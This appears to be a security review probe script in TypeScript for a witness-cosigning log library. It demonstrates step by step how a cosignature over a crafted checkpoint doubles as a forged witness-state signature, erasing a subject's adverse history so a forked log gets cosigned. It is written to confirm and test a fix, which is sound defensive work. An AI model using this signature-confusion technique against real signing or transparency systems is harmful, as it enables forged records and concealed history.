// Review probe (not part of the test suite; changes no source file).
// Finding F-8 / F-9: no domain separation between a witness's cosignature and its state signature.
// A witness cosigns `cp.body` exactly as submitted, and checkpoint validation allows extra fields.
// Can any issuer get a witness to sign a body that is also a valid, signed WitnessState?
// Run from the repository root: node review/probe-f8-state-forgery.ts
// Before the fix every forgery below succeeds; after it the witness refuses to cosign the crafted body.
import {
  GENESIS_HEAD,
  InMemoryMonotonicCounter,
  InMemoryWitnessStateStore,
  Issuer,
  LocalKeySigner,
  validateWitnessState,
  verifyCheckpoint,
  Witness,
  WITNESS_STATE_FORMAT,
  WITNESS_STATE_VERSION,
  witnessStateCommitment,
  type CommittedWitnessState,
  type WitnessState,
  type WitnessStateStore,
} from "../src/index.ts";

const S = "pair:seller-Z:buyer-1";
let now = Date.UTC(2026, 11, 1);
const clock = () => now;
const outcome = (e: unknown) => (e === undefined ? "accepted" : `refused: ${(e as Error).message.slice(0, 110)}`);
const tryRun = (f: () => unknown) => {
  try {
    f();
    return outcome(undefined);
  } catch (e) {
    return outcome(e);
  }
};

for (const mode of ["rollback guard, no store (v0.2.1 mode, AT-08e)", "shared state store (v0.2.2 mode)"] as const) {
  console.log(`\n== ${mode}`);
  const useStore = mode.startsWith("shared");
  const guard = new InMemoryMonotonicCounter();
  const store = new InMemoryWitnessStateStore();
  const signer = LocalKeySigner.generate();
  const w = new Witness("W", { signer, clock, ...(useStore ? { stateStore: store } : { rollbackGuard: guard }) });

  // 1. Honest history: payco logs positive, positive, adverse for S; W cosigns size 3.
  const payco = new Issuer("payco", { seed: "issuer:payco", clock });
  for (const o of ["positive", "positive", "adverse"] as const) payco.issue({ subject: S, context: "grocery", claimType: "fulfilment", outcome: o });
  w.submit(payco.checkpoint(S), payco.extensionProof(S, 0, 3));
  const honestState = w.exportState(); // the persistence point; advances the guard in v0.2.1 mode
  console.log(`honest state: stateSeq ${honestState.stateSeq}, logs ${honestState.logs.length}, guard ${guard.read()}`);

  // 2. Any party with an issuer key (here a brand-new one) submits a size-0 checkpoint whose body
  //    also carries every WitnessState field: an empty state with a huge sequence number.
  now += 1000;
  const mallory = new Issuer("mallory", { clock });
  const crafted = mallory.signArbitraryCheckpoint({
    issuer: mallory.id,
    subject: "anything",
    size: 0,
    head: GENESIS_HEAD,
    issuedAt: now,
    // extra fields, ignored by checkpoint validation but covered by both signatures:
    format: WITNESS_STATE_FORMAT,
    version: WITNESS_STATE_VERSION,
    witnessId: w.id,
    stateSeq: 1_000_000_000,
    logs: [],
    seen: [],
    evidence: [],
  } as never);
  console.log(`crafted checkpoint passes verifyCheckpoint: ${verifyCheckpoint(crafted)}`);
  let cosig: { signature: string };
  try {
    cosig = w.submit(crafted, []); // first contact, size 0: no record hashes needed
  } catch (e) {
    console.log(`witness cosigns the crafted checkpoint: ${outcome(e)}`);
    continue;
  }

  // 3. The cosignature over that body is also a valid witness-state signature.
  const forged = { ...(crafted.body as object), signature: cosig.signature };
  const problems = validateWitnessState(forged, w.id);
  console.log(`validateWitnessState(forged): ${problems.length === 0 ? "VALID (no problems)" : problems.join("; ")}`);

  // 4. The operator restores from storage an attacker could write (the at-rest tampering the state
  //    signature exists to detect). In v0.2.1 mode the counter does not object: 1e9 >= guard.
  let restored: Witness | undefined;
  const r = tryRun(() => {
    restored = useStore
      ? Witness.restore("W", forged, signer, { clock, stateStore: store })
      : Witness.restore("W", forged, signer, { clock, rollbackGuard: guard });
  });
  console.log(`Witness.restore(forged): ${r}`);
  if (!restored) continue;

  // 5. Effect: W has forgotten S's history. A rewritten history without the adverse record now gets a
  //    cosignature as a "first checkpoint", although W had cosigned the conflicting size-3 log.
  console.log(`restored latest(payco, S): ${restored.latest(payco.id, S, "v") === undefined ? "none (history erased)" : "present"}`);
  const shadow = new Issuer("payco", { seed: "issuer:payco", clock }); // the same issuer key
  for (let i = 0; i < 3; i++) shadow.issue({ subject: S, context: "grocery", claimType: "fulfilment", outcome: "positive" });
  const fork = shadow.checkpoint(S);
  console.log(`original W, fork submitted:  ${tryRun(() => Witness.restore("W2", honestState, signer, { clock }).submit(fork, shadow.extensionProof(S, 0, 3)))}`);
  console.log(`restored W, fork submitted:  ${tryRun(() => restored!.submit(fork, shadow.extensionProof(S, 0, 3)))}`);
}

// Store mode, attacker who can WRITE the store (the storage attacker of docs/threat-model.md).
// The record's commitment is an unkeyed SHA-256, so the attacker can compute it for the forged state.
// The stateSeq is a believable current+1, not a huge value.
{
  console.log("\n== shared state store, attacker can write the store record");
  const records = new Map<string, CommittedWitnessState>();
  const store: WitnessStateStore = {
    read: (id) => (records.has(id) ? structuredClone(records.get(id)!) : undefined),
    compareAndSwap: (id, expected, next) => {
      const cur = records.get(id);
      if ((cur?.commitment ?? null) !== expected) return false;
      if (cur !== undefined && !(next.stateSeq > cur.stateSeq)) return false;
      records.set(id, structuredClone(next));
      return true;
    },
  };
  const signer = LocalKeySigner.generate();
  const w = new Witness("W", { signer, clock, stateStore: store });
  const payco = new Issuer("payco", { seed: "issuer:payco", clock });
  for (const o of ["positive", "positive", "adverse"] as const) payco.issue({ subject: S, context: "grocery", claimType: "fulfilment", outcome: o });
  w.submit(payco.checkpoint(S), payco.extensionProof(S, 0, 3));
  const seqBefore = store.read(w.id)!.stateSeq;
  // Attacker submits once and predicts the witness's next stateSeq: seen++, accept++ = +2, so forge +3.
  now += 1000;
  const mallory = new Issuer("mallory", { clock });
  const forgedSeq = seqBefore + 3;
  const crafted = mallory.signArbitraryCheckpoint({
    issuer: mallory.id, subject: "anything", size: 0, head: GENESIS_HEAD, issuedAt: now,
    format: WITNESS_STATE_FORMAT, version: WITNESS_STATE_VERSION, witnessId: w.id, stateSeq: forgedSeq, logs: [], seen: [], evidence: [],
  } as never);
  let forged: WitnessState;
  try {
    forged = { ...(crafted.body as object), signature: w.submit(crafted, []).signature } as unknown as WitnessState;
  } catch (e) {
    console.log(`witness cosigns the crafted checkpoint: ${outcome(e)}`);
    // Without a cosignature the attacker has no witness signature to use. Even a state signed with the
    // witness key that carries extra fields is refused (second layer): shown in tests/v0.2.2-state-forgery.test.ts.
    process.exit(0);
  }
  console.log(`store stateSeq before ${seqBefore}, after the crafted submit ${store.read(w.id)!.stateSeq}, forged ${forgedSeq}`);
  records.set(w.id, { stateSeq: forgedSeq, commitment: witnessStateCommitment(forged), state: forged }); // raw write
  let loaded: Witness | undefined;
  console.log(`Witness.load after the raw write: ${tryRun(() => (loaded = Witness.load("W", store, signer, { clock })))}`);
  if (loaded) {
    console.log(`loaded latest(payco, S): ${loaded.latest(payco.id, S, "v") === undefined ? "none (history erased)" : "present"}`);
    const shadow = new Issuer("payco", { seed: "issuer:payco", clock });
    for (let i = 0; i < 3; i++) shadow.issue({ subject: S, context: "grocery", claimType: "fulfilment", outcome: "positive" });
    console.log(`original W (still running), fork submitted: ${tryRun(() => w.submit(shadow.checkpoint(S), shadow.extensionProof(S, 0, 3)))}`);
    console.log(`loaded W, fork submitted:                  ${tryRun(() => loaded!.submit(shadow.checkpoint(S), shadow.extensionProof(S, 0, 3)))}`);
  }
  // Control: the same raw write of a GENUINE older state needs no forgery; this is store rollback (10d c).
  // Control 2: a raw write of a modified genuine state without the key fails the signature check.
  const genuine = store.read(w.id)!.state;
  const tampered = structuredClone(genuine);
  tampered.logs = [];
  tampered.stateSeq += 1;
  records.set(w.id, { stateSeq: tampered.stateSeq, commitment: witnessStateCommitment(tampered), state: tampered });
  console.log(`control, raw write of an edited genuine state: Witness.load ${tryRun(() => Witness.load("W", store, signer, { clock }))}`);
}
